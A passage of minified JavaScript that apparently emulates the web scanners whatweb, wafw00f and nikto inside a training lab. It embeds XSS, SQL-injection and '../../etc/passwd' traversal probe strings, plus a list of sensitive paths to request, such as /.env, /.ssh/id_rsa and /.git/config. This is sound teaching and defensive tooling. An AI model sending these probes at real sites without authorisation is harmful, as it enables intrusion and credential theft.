`),0}let n=[...s];if(t["input-file"]){let C=t["input-file"]==="/dev/stdin"?e.stdin??"":xe(e,t["input-file"]);if(C===null)return e.err(`whatweb: cannot read ${t["input-file"]}: ${tt(e,t["input-file"])}
`),1;n.push(...Pe(C).map(N=>N.trim()).filter(Boolean))}if(!n.length)return e.out(`
Usage: whatweb [options] <URLs>

<TARGETs>		Enter URLs, hostnames, IP adresses, filenames or
			IP ranges in CIDR format, for example 10.20.4.0/24.
--input-file=FILE, -i	Read targets from a file.
--aggression, -a=LEVEL	Set the aggression level. Default: 1.
--list-plugins, -l	List all plugins.
--verbose, -v		Verbose output includes plugin descriptions.

Note: This is the short usage help. For the complete usage help use -h or --help.
`),1;let o=t.aggression??"1";if(!/^[134]$/.test(o))return e.err(`Aggression level must be 1, 3 or 4
`),1;n=n.flatMap(C=>Ki(C)??[C]).map(C=>(t["url-prefix"]??"")+C+(t["url-suffix"]??""));let u=t["follow-redirect"]??"always",i=(t.color??t.colour)==="always"||(t.color??t.colour)!=="never"&&e.tty?He:Object.fromEntries(Object.keys(He).map(C=>[C,""])),h=(t.header??[]).map(C=>{let N=C.indexOf(":");return[C.slice(0,N<0?void 0:N).trim(),N<0?"":C.slice(N+1).trim()]});t.cookie&&h.push(["Cookie",t.cookie]),t.user&&h.push(["Authorization","Basic "+it(ze(t.user))]);let q=new Ye(e,{via:"whatweb",ua:t["user-agent"]??"WhatWeb/0.6.4",proxy:t.proxy,insecure:!0,timeout:t["open-timeout"]??15,threads:t["max-threads"]??25,extra:h}),p=[],S=[],m=[],P=[],O=C=>{m.push(C),t["no-errors"]||e.err(`${i.red}${C}${i.r}
`)},y=0;for(let C of n){let N=/^https?:\/\//i.test(C)?C:"http://"+C,Z=Oe(N);if(!Z){O(`ERROR Opening: ${N} - Invalid URL`);continue}Z.target==="/"&&!/^https?:\/\/[^/]+\//.test(N)&&(N+="/");for(let _=0;_<(t["max-redirects"]??10)+1;_++){let x=await q.send({url:N}),U=Oe(N);if(!x.ok){y=1;let Q=x.error;O(`ERROR Opening: ${N} - ${Q.code==="dns"?`no address for ${U.hostname}`:Q.code==="refused"?`Connection refused - connect(2) for "${U.hostname}" port ${U.port}`:Q.code==="timeout"?"execution expired":Q.code==="tls"?"SSL_connect returned=1 errno=0 state=error: wrong version number":Q.code==="proxy"?`Failed to open TCP connection to the proxy (${Q.text})`:Q.text}`);break}x.keep();let X=Qi(x,N,t);if(+o>=3){let Q=X.find(([c])=>c==="Quillpress"||c==="WordPress"||c==="Girder");if(Q&&!Q[1].length)for(let[c,v]of[["readme.html",/version\s+([\d.]+)/i],["feed/",/\?v=([\d.]+)/],["core/CHANGELOG.txt",/\b(\d+\.\d+(?:\.\d+)?)\b/]]){let E=await q.send({url:Ve(N,"/"+c)}),I=E.ok&&E.status===200&&v.exec(E.text);if(I){Q[1].push(I[1]),Q[2]+=`, /${c}`;break}}}let Y=`${x.status} ${x.reason||""}`.trim(),H=(Q,c)=>c.map(v=>`[${c===X?"":i[Q==="Title"?"yel":/^[\d.]+$/.test(v)?"grn":"cyn"]}${v}${i.r}]`).join(""),F=Q=>X.map(([c,v])=>`${Q?i.b:""}${c}${Q?i.r:""}${c==="Title"||c==="Cookies"||c==="Script"||c==="Email"||c==="HttpOnly"||c==="PasswordField"?v.length?Q?H(c,[v.join(",")]):`[${v.join(",")}]`:"":Q?H(c,v):v.map(E=>`[${E}]`).join("")}`).join(", ");p.push(`${N} [${Y}] ${F(!1)}`),!t.quiet&&!t.verbose&&e.out(`${i.bblu}${N}${i.r} [${Y}] ${F(!0)}
`),P.push({target:N,http_status:x.status,request_config:{headers:{"User-Agent":t["user-agent"]??"WhatWeb/0.6.4"}},plugins:Object.fromEntries(X.map(([Q,c])=>[Q,c.length?/^[\d.]+$/.test(c[0])?{version:c}:{string:c}:{}]))});let V=(Q,c=58)=>{let v=[],E="";for(let I of Q.split(" "))(E+I).length>c&&(v.push(E),E=""),E+=I+" ";return v.push(E),v.map(I=>`	${I}`).join(`
`)},ne=X.find(([Q])=>Q==="Title")?.[1][0],J=`WhatWeb report for ${N}
Status    : ${Y}
Title     : ${ne??"<None>"}
IP        : ${x.ip}
Country   : RESERVED, ZZ

Summary   : ${X.filter(([Q])=>!["Title","IP","Country"].includes(Q)).map(([Q,c])=>Q+c.map(v=>`[${v}]`).join("")).join(", ")}

Detected Plugins:
${X.filter(([Q])=>!["Title","IP","Country"].includes(Q)).map(([Q,c,v])=>`[ ${Q} ]
${V(to[Q]??os[Q]?.about??"")}

${c.map(E=>`	${/^[\d.]+$/.test(E)?"Version      ":"String       "}: ${E}${v?` (from ${v})`:""}
`).join("")}${os[Q]?.site?`	Website     : ${os[Q].site}
`:""}`).join(`
`)}
HTTP Headers:
	HTTP/1.1 ${Y}
${[...x.headers].map(([Q,c])=>`	${Q}: ${c}
`).join("")}	

`;S.push(J),t.verbose&&!t.quiet&&e.out(J);let ce=x.status>=300&&x.status<400?Ve(N,x.headers.get("location")??""):null;if(!ce||u==="never"||u==="same-site"&&Oe(ce)?.hostname!==U.hostname||u==="meta-only"||!/^https?:/.test(ce))break;if(_>=(t["max-redirects"]??10)){O(`ERROR Too many redirects: ${N}`);break}N=ce}}for(let[C,N]of[["log-brief",p.map(Z=>Z+`
`).join("")],["log-verbose",S.join("")],["log-errors",m.map(Z=>Z+`
`).join("")],["log-json",`[
${P.map(Z=>JSON.stringify(Z)).join(`,
`)}
]
`]])t[C]&&Ie(e,t[C],N);return e.sh.note("whatweb",p.length),0}var St=(e,t)=>s=>s.headers.all(e).some(n=>t.test(n)),ys=e=>t=>t.headers.all("set-cookie").some(s=>e.test(s)),Kt=e=>t=>e.test(t.text),Gt=(...e)=>t=>e.some(s=>s(t)),Ks=[["Cloudflare","Cloudflare Inc.",Gt(St("server",/cloudflare/i),St("cf-ray",/.+/),ys(/^__cfduid/))],["AWS Elastic Load Balancer","Amazon",Gt(St("x-amz-id",/.+/),St("x-amz-request-id",/.+/),St("server",/awselb/i),ys(/^aws.?alb=/i))],["ModSecurity","SpiderLabs",Gt(St("server",/mod_security|NYOB/i),Kt(/This error was generated by Mod.?Security|rules of the mod.security.module|mod.security.rules triggered/i))],["BIG-IP AP Manager","F5 Networks",Gt(ys(/^BIGipServer/i),ys(/^MRHSession/))],["BIG-IP AppSec Manager","F5 Networks",Kt(/The requested url was rejected[\s\S]{0,300}support id/i)],["Kona SiteDefender","Akamai",St("server",/AkamaiGHost/i)],["Incapsula","Imperva Inc.",Gt(ys(/^(incap_ses|visid_incap)/i),Kt(/incapsula incident id/i))],["Sucuri CloudProxy","Sucuri Inc.",Gt(St("x-sucuri-id",/.+/),St("server",/Sucuri/i),Kt(/Access Denied - Sucuri/i))],["Wordfence","Defiant",Kt(/Generated by Wordfence|This response was generated by Wordfence/i)],["Barracuda","Barracuda Networks",ys(/^barra_counter_session|^BNI__BARRACUDA/i)],["FortiWeb","Fortinet",Gt(ys(/^FORTIWAFSID/),Kt(/FortiGate Application Control|Web Page Blocked![\s\S]*fgd_icon/i))],["Azure Application Gateway","Microsoft",Gt(St("server",/Microsoft-Azure-Application-Gateway/i),Kt(/403 ModSecurity Action|Microsoft-Azure-Application-Gateway/))],["NAXSI","NBS Systems",Gt(St("x-data-origin",/^naxsi/i),St("server",/naxsi/i))],["Shadow Daemon","Zecure",Kt(/request forbidden by administrative rules/i)],["Breakwater","fictional",Gt(St("server",/^Breakwater/i),St("x-breakwater",/.+/i),St("x-waf",/breakwater/i),Kt(/Breakwater (Web Application Firewall|WAF|reference)/i))],["Harbour Shield","fictional",Gt(St("x-harbour-shield",/.+/),St("server",/Harbour ?Shield/i),Kt(/Harbour ?Shield/))]],Zi=`Usage: wafw00f url1 [url2 [url3 ... ]]
example: wafw00f https://shop.example/

Options:
  -h, --help            show this help message and exit
  -v, --verbose         Enable verbosity, multiple -v options increase
                        verbosity
  -a, --findall         Find all WAFs which match the signatures, do not stop
                        testing on the first one
  -r, --noredirect      Do not follow redirections given by 3xx responses
  -t TEST, --test=TEST  Test for one specific WAF
  -o OUTPUT, --output=OUTPUT
                        Write output to csv, json or text file depending on
                        file extension. For stdout, specify - as filename.
  -i INPUT, --input-file=INPUT
                        Read targets from a file.
  -l, --list            List all WAFs that WAFW00F is able to detect
  -p PROXY, --proxy=PROXY
                        Use an HTTP proxy to perform requests
  -V, --version         Print out the current version of WafW00f and exit.
  -T TIMEOUT, --timeout=TIMEOUT
                        Set the timeout for the requests.
  --no-colors           Disable ANSI colors in output.
`;async function Nr(e){let{o:t,rest:s}=lt(e.args,{"v|verbose":"count","a|findall":"bool","r|noredirect":"bool","t|test":"str","o|output":"str","f|format":"str","i|input-file":"str","l|list":"bool","p|proxy":"str","V|version":"bool","H|headers":"str","T|timeout":"int","no-colors":"bool","h|help":"bool"},{abbrev:!0,on:(p,S)=>new ye(`Usage: wafw00f url1 [url2 [url3 ... ]]
example: wafw00f https://shop.example/

wafw00f: error: ${p==="value"?`${S.length>1?"--":"-"}${S} option requires 1 argument`:`no such option: ${S}`}`,2)});if(t.help)return e.out(Zi),0;let n=e.tty&&!t["no-colors"]?He:Object.fromEntries(Object.keys(He).map(p=>[p,""]));if(t.version)return e.out(`[+] The version of WAFW00F you have is v2.4.2
`),0;if(t.list)return e.out(`[+] Can test for these WAFs:

  WAF Name                        Manufacturer
  --------                        ------------

${Ks.map(([p,S])=>`  ${p.padEnd(32)}${S}`).join(`
`)}
`),0;let o=[...s];if(t["input-file"]){let p=xe(e,t["input-file"]);if(p===null)return e.err(`ERROR:wafw00f:File ${t["input-file"]} could not be read. No targets loaded.
`),1;o.push(...Pe(p).map(S=>S.trim()).filter(Boolean))}if(!o.length)throw new ye(`Usage: wafw00f url1 [url2 [url3 ... ]]
example: wafw00f https://shop.example/

wafw00f: error: No test target specified.`,2);let u=t.headers?xe(e,t.headers):"";if(u===null)return e.err(`CRITICAL:wafw00f:Unable to open file ${t.headers}
`),1;let i=Pe(u??"").map(p=>/^([^:\s]+):\s*(.*)$/.exec(p.trim())).filter(Boolean).map(p=>[p[1],p[2]]),h=[];t.output!=="-"&&e.out(`
        ~ WAFW00F : v2.4.2 ~
        The Web Application Firewall Fingerprinting Toolkit

`);let q=p=>{t.output!=="-"&&e.out(p)};for(let p of o){/^https?:\/\//.test(p)||(p="https://"+p);let S=p;q(`[*] Checking ${S}
`);let m=Oe(p);if(!m)return e.err(`CRITICAL:wafw00f:The url ${p} is not well formed
`),1;let P=new Ye(e,{via:"wafw00f",ua:"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",proxy:t.proxy,insecure:!0,timeout:t.timeout??7,extra:[["Accept","text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"],["Accept-Language","en-US,en;q=0.5"],...i]}),O=(V,ne={})=>{let J=p+(/[?]/.test(p)?"&":(m.path==="/"&&!/\/$/.test(p)?"/":"")+(V?"?":"")),ce={url:V?J+V:p,...ne};return t.noredirect?P.send(ce):P.follow(ce)},y=await O("");if(!y.ok){e.err(`ERROR:wafw00f:Something went wrong HTTP${m.scheme==="https"?"S":""}ConnectionPool(host='${m.hostname}', port=${m.port}): Max retries exceeded with url: ${m.target} (Caused by ${y.error.code==="dns"?`NameResolutionError("HTTPConnection(host='${m.hostname}', port=${m.port}): Failed to resolve '${m.hostname}' ([Errno -2] Name or service not known)")`:y.error.code==="refused"?`NewConnectionError("HTTPConnection(host='${m.hostname}', port=${m.port}): Failed to establish a new connection: [Errno 111] Connection refused")`:`ConnectTimeoutError(${y.error.text})`})
ERROR:wafw00f:Site ${m.hostname} appears to be down
`);continue}let C='<script>alert("XSS");<\/script>',N="UNION SELECT ALL FROM information_schema AND ' or SLEEP(5) or '",Z="../../etc/passwd",_=(V,ne)=>`${V}=${encodeURIComponent(ne)}`,U=ut(p).str(3,"abcdefghijklmnop"),X=await O([_("a",C),_("b",N),_("c",Z)].join("&")),Y=V=>Ks.filter(([ne])=>!V||ne.toLowerCase()===V.toLowerCase()).filter(([,,ne])=>ne(y)||X.ok&&ne(X));if(t.test){Ks.some(([V])=>V.toLowerCase()===t.test.toLowerCase())?q(Y(t.test).length?`[+] The site ${S} is behind ${t.test} WAF.
`:`[-] WAF ${t.test} was not detected on ${S}
`):q(`[-] WAF ${t.test} was not found in our list
Use the --list option to see what is available
`);continue}let H=Y();t.findall||(H=H.slice(0,1));let F={url:S,detected:!1,firewall:"None",manufacturer:"None"};if(H.length)X.keep?.(),q(`[+] The site ${n.blu}${S}${n.r} is behind ${n.cyn}${H.map(([V,ne])=>`${V} (${ne})`).join(" and/or ")}${n.r} WAF.
`),Object.assign(F,{detected:!0,firewall:H[0][0],manufacturer:H[0][1]});else{q(`[+] Generic Detection results:
`);let V=null,ne=y.status,J=await O("",{headers:[["User-Agent",""]]});J.ok&&J.status!==ne&&(V=`The server returned a different response code when a request didn't contain the User-Agent header.
Normal response code is "${ne}", while the response code to a modified request is "${J.status}"`);for(let[ce,Q,c]of[["s",C,"cross-site scripting attack"],["page",Z,"a file inclusion attack"],["id",N,"a SQL injection attack"]])if(!V){let v=await O(_(U+ce[0],Q));v.ok?v.status!==ne?V=`The server returns a different response code when an attack string is used.
Normal response code is "${ne}", while the response code to ${c} is "${v.status}"`:(v.headers.get("server")??"")!==(y.headers.get("server")??"")&&(V=`The server header is different when an attack is detected.
The server header for a normal response is "${y.headers.get("server")}", while the server header a response to an attack is "${v.headers.get("server")}",`):V="Blocking is being done at connection/packet level."}V?(q(`[*] The site ${n.blu}${S}${n.r} seems to be behind a WAF or some sort of security solution
[~] Reason: ${V}
`),Object.assign(F,{detected:!0,firewall:"Generic",manufacturer:"Unknown"})):q(`[-] No WAF detected by the generic detection
`)}q(`[~] Number of requests: ${P.n}
`),h.push(F),e.sh.note("wafw00f",F.firewall)}if(t.output){let p=t.format??/\.(\w+)$/.exec(t.output)?.[1]??"txt",S=p==="json"?JSON.stringify(h,null,2)+`
`:p==="csv"?`url,detected,firewall,manufacturer
`+h.map(m=>`${m.url},${m.detected?"True":"False"},${m.firewall},${m.manufacturer}
`).join(""):h.map(m=>`${m.url}   ${m.firewall} (${m.manufacturer})
`).join("");t.output==="-"?e.out(S):Ie(e,t.output,S)}return 0}var Zs="https://developer.mozilla.org/en-US/docs/Web/HTTP/",Us="-".repeat(75),Yi=[[/Apache\/(\d[\d.]*)/,"Apache","2.4.68","600050"],[/nginx\/(\d[\d.]*)/,"nginx","1.31.3","600575"],[/PHP\/(\d[\d.]*)/,"PHP","8.5.8","600625"],[/OpenSSL\/(\d[\w.]*)/,"OpenSSL","4.0.1","600595"],[/Python\/(\d[\d.]*)/,"Python","3.14.6","600652"],[/Werkzeug\/(\d[\d.]*)/,"Werkzeug","3.1.8","601310"],[/Microsoft-IIS\/(\d[\d.]*)/,"Microsoft-IIS","10.0","600376"]],ea=(e,t)=>{let s=e.split(".").map(o=>parseInt(o)||0),n=t.split(".").map(o=>parseInt(o)||0);for(let o=0;o<4;o++)if((s[o]??0)!==(n[o]??0))return(s[o]??0)<(n[o]??0);return!1},ta=[["001406","3","/server-status",/Server Version|Apache Server Status/i,"The mod_status module reveals Apache information. Comment out the lines in the Apache configuration or restrict access.","https://httpd.apache.org/docs/2.4/mod/mod_status.html"],["001407","3","/server-info",/Server Information|Server Settings/i,"The mod_info module reveals Apache information.","https://httpd.apache.org/docs/2.4/mod/mod_info.html"],["007352b","3","/.git/HEAD",/^(ref: |[0-9a-f]{40})/,"Git HEAD file found. Full repo details may be present.",""],["007353","3","/.git/index",/^DIRC/,"Git Index file may contain directory listing information.",""],["007354","3","/.git/config",/\[core\]/,"Git config file found. Infos about repo details may be present.",""],["007355","3","/.gitignore",!0,".gitignore file found. It is possible to grasp the directory structure.",""],["007356","3","/.svn/wc.db",!0,"Subversion database found. The source code may be readable.",""],["007280","3","/.env",/^[A-Z][A-Z0-9_]*=/m,".env file found. The .env file may contain credentials.",""],["007281","3","/.env.bak",/^[A-Z][A-Z0-9_]*=/m,"Copy of a .env file found. It may contain credentials.",""],["002743","3","/.bash_history",!0,"A user's home directory may be set to the web root, the shell history was retrieved. This should not be accessible via the web.",""],["002739","3","/.htpasswd",/.:.+/,"Contains authorization information.",""],["006000","3","/.DS_Store",!0,"Apache on Mac OSX will serve the .DS_Store file, which contains sensitive information.","CVE-2001-1446"],["002757","3","/.ssh/id_rsa",/PRIVATE KEY/,"A private key was found.",""],["003233","2","/icons/README",/Public Domain Icons|icons/i,"Apache default file found.","https://www.vntweb.co.uk/apache-restricting-access-to-iconsreadme/"],["003000","2","/icons/",/Index of \//i,"Directory indexing found.","http://projects.webappsec.org/w/page/13246922/Directory%20Indexing"],["000812","3","/phpinfo.php",/PHP Version|phpinfo\(\)/,"Output from the phpinfo() function was found.",""],["000813","3","/info.php",/PHP Version|phpinfo\(\)/,"PHP is installed, and a test script which runs phpinfo() was found. This gives a lot of system information.","CWE-552"],["000814","3","/test.php",/PHP Version|phpinfo\(\)/,"PHP is installed, and a test script which runs phpinfo() was found. This gives a lot of system information.","CWE-552"],["000997","3","/config.php",/<\?php/,"PHP Config file may contain database IDs and passwords.",""],["000998","3","/config.php.bak",!0,"Copy of a configuration file found. It may contain database IDs and passwords.",""],["000999","3","/config.php~",!0,"Copy of a configuration file found, left by an editor.",""],["001000","3","/config.php.old",!0,"Copy of a configuration file found.",""],["000301","3","/web.config",/<configuration/,"ASP config file is accessible.",""],["000323","3","/trace.axd",/Application Trace/,"The .NET IIS server has application tracing enabled. This could allow an attacker to view the last 50 web requests.",""],["000324","3","/elmah.axd",/Error Log for/,"ELMAH error log is accessible.",""],["006230","2","/admin/",/password|log ?in|sign ?in/i,"Admin login page/section found.",""],["006231","2","/admin.php",/password|log ?in|sign ?in/i,"Admin login page/section found.",""],["006232","2","/login.php",/password/i,"Admin login page/section found.",""],["006233","2","/administrator/",/password|log ?in|sign ?in/i,"Admin login page/section found.",""],["006234","2","/manager/html",/Tomcat|manager/i,"Default Tomcat Manager / Host Manager interface found.",""],["001795","b","/phpmyadmin/",/phpMyAdmin/i,"phpMyAdmin directory found.",""],["001796","b","/adminer.php",/Adminer/,"A database tool was found and should be protected.",""],["001626","1","/console",/debugger|console/i,"A console for developers answers. It may run code.",""],["007400","3","/actuator",/"_links"/,"Spring Boot Actuator found. It may give away settings and memory.",""],["007401","3","/actuator/env",/propertySources/,"Spring Boot Actuator shows its environment, which may contain credentials.",""],["007402","3","/actuator/heapdump",!0,"A copy of the memory can be downloaded.",""],["007410","3","/swagger.json",/"(swagger|openapi)"/,"API description found.",""],["007411","3","/openapi.json",/"openapi"/,"API description found.",""],["007412","3","/swagger-ui/",/swagger/i,"API description found.",""],["007413","3","/graphql",/query|graphi?ql/i,"A GraphQL endpoint answers.",""],["007420","3","/composer.json",/"require"/,"PHP Composer configuration file reveals configuration information.","https://getcomposer.org/"],["007421","3","/composer.lock",/"packages"/,"PHP Composer configuration file reveals configuration information.","https://getcomposer.org/"],["007422","3","/package.json",/"(dependencies|name)"/,"Node.js package file found. It may contain sensitive information.",""],["007423","3","/Dockerfile",/^FROM /m,"Dockerfile found.",""],["007424","3","/docker-compose.yml",/services:/,"Docker Compose file found. It may contain credentials.",""],["006181","3","/wp-login.php",/WordPress/,"Wordpress login found.",""],["006182","3","/readme.html",/WordPress/,"This WordPress file reveals the installed version.",""],["006190","3","/qp-login.php",/Quillpress/,"Quillpress login found.",""],["006191","3","/readme.html",/Quillpress/,"This Quillpress file reveals the installed version.",""],["006192","3","/qp-content/uploads/",/Index of \//,"Directory indexing found.",""],["006193","3","/qp-json/qp/v2/users",/"slug"/,"The API names the authors of the site.",""],["006194","3","/qp-config.php.bak",!0,"Copy of the Quillpress configuration found. It contains the password of the database.",""],["006195","3","/xmlrpc.php",/XML-RPC/i,"xmlrpc.php was found.",""],["006196","3","/core/CHANGELOG.txt",/Girder|Drupal/,"A change log reveals the installed version.",""],["006197","3","/CHANGELOG.txt",!0,"A changelog was found.",""],["001735","1","/install.php",/install/i,"install.php file found.",""],["001736","1","/crossdomain.xml",/allow-access-from domain="\*"/,"contains a full wildcard entry.","http://jeremiahgrossman.blogspot.com/2008/05/crossdomainxml-invites-cross-site.html"]],sa=["/backup/","/test/","/old/","/dev/","/staging/","/tmp/","/temp/","/logs/","/log/","/private/","/internal/","/uploads/","/files/","/install/","/setup/","/config/","/db/","/export/","/reports/","/error_log","/debug.log","/access.log","/users.csv","/dump.sql","/database.sql","/backup.sql","/db.sql","/backup.zip","/backup.tar.gz","/site.zip","/www.zip","/old.zip"],kn=`
   Options:
       -Add-header         Add HTTP headers (can be used multiple times)
       -Display+           Turn on/off display outputs:
                               1     Show redirects
                               2     Show cookies received
                               3     Show all 200/OK responses
                               4     Show URLs which require authentication
                               V     Verbose output
       -Format+            Save file (-o) format: csv, json, htm, txt
       -Help               This help information
       -host+              Target host/URL
       -id+                Host authentication to use, format is id:pass
       -maxtime+           Maximum testing time per host (e.g., 1h, 60m, 3600s)
       -no404              Disables nikto attempting to guess a 404 page
       -nossl              Disables the use of SSL
       -output+            Write output to this file
       -Pause+             Pause between tests (seconds)
       -port+              Port to use (default 80)
       -root+              Prepend root value to all requests, format is /directory
       -ssl                Force ssl mode on port
       -Tuning+            Scan tuning:
                               1     Interesting File / Seen in logs
                               2     Misconfiguration / Default File
                               3     Information Disclosure
                               b     Software Identification
                               x     Reverse Tuning Options (i.e., include all except specified)
       -timeout+           Timeout for requests (default 10 seconds)
       -useragent          Over-rides the default useragent
       -useproxy           Use the proxy, for example http://127.0.0.1:8118
       -vhost+             Virtual host (for Host header)
       -Version            Print plugin and database versions
   		+ requires a value

   Not simulated in this lab: -evasion -mutate -Plugins -Cgidirs -dbcheck

`;async function Or(e){let t={"h|host|url":"str","p|port":"str",ssl:"bool",nossl:"bool","o|output":"str","F|Format|format":"str","T|Tuning|tuning":"str",id:"str","Add-header|add-header":"many",useragent:"str",useproxy:"str",maxtime:"str",timeout:"int","Pause|pause":"float",root:"str",vhost:"str","D|Display|display":"str",no404:"bool",nointeractive:"bool",nolookup:"bool",nocheck:"bool",followredirects:"bool",ask:"str",C:"str",Cgidirs:"str",evasion:"str",mutate:"str",Plugins:"str",H:"bool",Help:"bool",help:"bool",V:"bool",Version:"bool"};e.args[e.args.length-1]==="-useproxy"&&e.args.push("http://127.0.0.1:8118");let{o:s,rest:n}=lt(e.args,t,{on:(a,r)=>new ye(a==="value"?`Option ${r} requires an argument
${kn}`:`Unknown option: ${r.replace(/^-+/,"")}
${kn}`,1)});if(s.H||s.Help||s.help)return e.out(kn),0;if(s.V||s.Version)return e.out(`Nikto 2.6.1 (simulated data base)
`),0;for(let a of["evasion","mutate","Plugins"])if(s[a])return e.err(`+ ERROR: -${a} is not simulated here
`),1;let o=s.url??n[0],u=Object.fromEntries(Object.keys(He).map(a=>[a,""])),i=[],h="",q=a=>{e.out(a+`
`),h+=a+`
`};if(q("- Nikto v2.6.1"),!o)return q(Us+`
+ ERROR: No host (-host) specified`),e.err(kn),1;let p=Oe(/^https?:\/\//i.test(o)?o:`${s.ssl||/^(443|8443)$/.test(s.port??"")?"https":"http"}://${o}`);if(!p)return q(`+ ERROR: Cannot resolve hostname '${o}'`),1;if(/^\d+$/.test(s.port??"")){let a=s.ssl?"https":s.nossl?"http":/443$/.test(s.port)?"https":p.scheme;p=Oe(`${a}://${p.hostname}:${s.port}${p.path}`)}else s.ssl&&p.scheme==="http"&&(p=Oe(`https://${p.host}${p.path}`));if(!p)return q(`+ ERROR: Invalid port specified: ${s.port}`),1;let S=[];for(let a of s["add-header"]??[]){let r=a.indexOf(":");r>0&&S.push([a.slice(0,r).trim(),a.slice(r+1).trim()])}s.id&&S.push(["Authorization","Basic "+it(ze(s.id.split(":").slice(0,2).join(":")))]),s.vhost&&S.push(["Host",s.vhost]);let m=`${p.scheme}://${p.host}`,P=(s.root??(p.path==="/"?"":p.path)).replace(/\/$/,""),O=new Ht(e.sh.now),y=new Ye(e,{via:"nikto",ua:s.useragent??"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Nikto/2.6.1",proxy:s.useproxy,insecure:!0,timeout:s.timeout??10,threads:1,delay:(s.pause??0)*1e3,extra:S,jar:O}),C=e.sh.now(),N=s.maxtime?wn(/^\d+$/.test(s.maxtime)?s.maxtime+"s":s.maxtime):null,Z=(a,r="GET",l={})=>y.send({method:r,url:m+P+a,...l}),_=new Set((s.display??"").split("")),x=await Z("/");if(q(Us),!x.ok){let a=x.error;return q(a.code==="dns"?`+ ERROR: Cannot resolve hostname '${p.hostname}'`:`+ ERROR: ${a.code==="proxy"?`Unable to connect to the proxy: ${a.text}`:`Unable to connect to ${p.hostname}:${p.port}. (${a.code==="refused"?"connect failed: Connection refused":a.code==="timeout"?"connect failed: timed out":a.text})`}`),q(Us+`
+ 0 host(s) tested`),1}let U=a=>Ze("%Y-%m-%d %H:%M:%S",a)+" (GMT0)",X=x.headers.get("server");if(q(`+ Target IP:          ${x.ip}
+ Target Hostname:    ${p.hostname}
+ Target Port:        ${p.port}`),s.vhost&&q(`+ Virtual Host:       ${s.vhost}`),x.cert){let a=x.cert;q(`${Us}
+ SSL Info:           Subject:  /CN=${a.cn}
                      Altnames: ${(a.san??[]).join(", ")}
                      Ciphers:  ${x.tls?.cipher??"TLS_AES_256_GCM_SHA384"}
                      Issuer:   /CN=${a.issuer?.cn??a.issuer??a.cn}`)}q(`+ Platform:           ${/Ubuntu|Debian|Unix|CentOS|nginx/i.test(X??"")?"Linux/Unix":/IIS|Win/i.test(X??"")?"Windows":"Unknown"}
+ Start Time:         ${U(C)}
${Us}
+ Server: ${X??"No banner retrieved"}`);let Y=new Set,H=(a,r,l,f)=>{Y.has(a+r)||(Y.add(a+r),f?.keep?.(),q(`+ [${a}] ${r}${l?` See: ${l}`:""}`),i.push({id:a,msg:r,link:l,method:"GET",url:f?.url??m}))},F=(a,r,l,f,g)=>H(a,`${P}${r}: ${l}`,f,g),V=/\b(10\.\d+\.\d+\.\d+|192\.168\.\d+\.\d+|172\.(?:1[6-9]|2\d|3[01])\.\d+\.\d+)\b/,ne=new Set("server date content-type content-length connection last-modified etag accept-ranges set-cookie location cache-control expires pragma vary transfer-encoding content-encoding keep-alive www-authenticate allow content-language x-frame-options strict-transport-security x-content-type-options referrer-policy permissions-policy content-security-policy x-xss-protection content-disposition age access-control-allow-origin cross-origin-opener-policy cross-origin-resource-policy".split(" ")),J=(a,r)=>{for(let l of a.headers.all("set-cookie")){let f=l.split("=")[0];p.scheme==="https"&&!/;\s*secure/i.test(l)&&H("999961",`${r}: Cookie ${f} created without the secure flag.`,Zs+"Cookies",a),/;\s*httponly/i.test(l)||H("000029",`${r}: Cookie ${f} created without the httponly flag.`,Zs+"Cookies",a),_.has("2")&&q(`+ ${r}: sent cookie: ${l}`);let g=V.exec(l);g&&H("999980",`${r}: IP address found in the '${f}' cookie. The IP is "${g[1]}".`,"https://portswigger.net/kb/issues/00600300_private-ip-addresses-disclosed",a)}for(let[l,f]of a.headers){let g=l.toLowerCase();if(ne.has(g)){let z=g==="location"?null:g!=="set-cookie"&&V.exec(f);z&&H("999979",`${r}: IP address found in the '${g}' header. The IP is "${z[1]}".`,"https://portswigger.net/kb/issues/00600300_private-ip-addresses-disclosed",a),g==="access-control-allow-origin"&&!Y.has("acao")&&(Y.add("acao"),H("999986",`${r}: Retrieved access-control-allow-origin header: ${f}.`,"",a));continue}Y.has("h:"+g)||(Y.add("h:"+g),/^x-powered-by$|^x-aspnet-version$|^via$|^x-generator$/.test(g)?H("999986",`${r}: Retrieved ${g} header: ${f}.`,"",a):H("999100",`${r}: Uncommon header '${g}' found, with contents: ${f.slice(0,120)}.`,"",a))}};J(x,`${P}/`),x.status>=300&&x.status<400&&q(`+ Root page / redirects to: ${x.headers.get("location")}`);let ce=await Z(`/${ut(m).str(8)}.php`),Q=await Z(`/${Qt(ut(m+"2"))}/`),c=await Z(`/${ut(m+"3").str(10)}`),v=[ce,Q,c].filter(a=>a.ok).map(a=>({status:a.status,size:a.body.length,sum:mt(a.text.replace(/[0-9a-f]{8,}|\/[\w.-]+/gi,""))})),E=a=>a.ok&&a.status===200&&(s.no404||!v.some(r=>r.status===200&&(r.size===a.body.length||r.sum===mt(a.text.replace(/[0-9a-f]{8,}|\/[\w.-]+/gi,"")))));q("+ No CGI Directories found (use '-C all' to force check all possible dirs). CGI tests skipped.");let I=x.status>=300&&x.status<400?await y.follow({url:m+P+"/"}):x,b=I.ok?I:x;for(let[a,r]of[["permissions-policy","Headers/Permissions-Policy"],["referrer-policy","Headers/Referrer-Policy"],["content-security-policy","CSP"],["x-content-type-options","Headers/X-Content-Type-Options"],["strict-transport-security","Headers/Strict-Transport-Security"]])!b.headers.has(a)&&(a!=="strict-transport-security"||p.scheme==="https")&&H("013587",`${P}/: Suggested security header missing: ${a}.`,Zs+r,b);!b.headers.has("x-frame-options")&&!/frame-ancestors/i.test(b.headers.get("content-security-policy")??"")&&H("999957",`${P}/: The anti-clickjacking X-Frame-Options header is not present.`,Zs+"Headers/X-Frame-Options",b),/max-age=0\b/.test(b.headers.get("strict-transport-security")??"")&&H("999971",`${P}/: The site uses TLS and the Strict-Transport-Security HTTP header is set with max-age=0, which effectively disables it.`,"",b);let $=`${X??""} ${b.headers.get("x-powered-by")??""}`;for(let[a,r,l,f]of Yi){let g=a.exec($);g&&ea(g[1],l)&&H(f,`${r}/${g[1]} appears to be outdated (current is at least ${l}).`,"",x)}if(x.cert){let 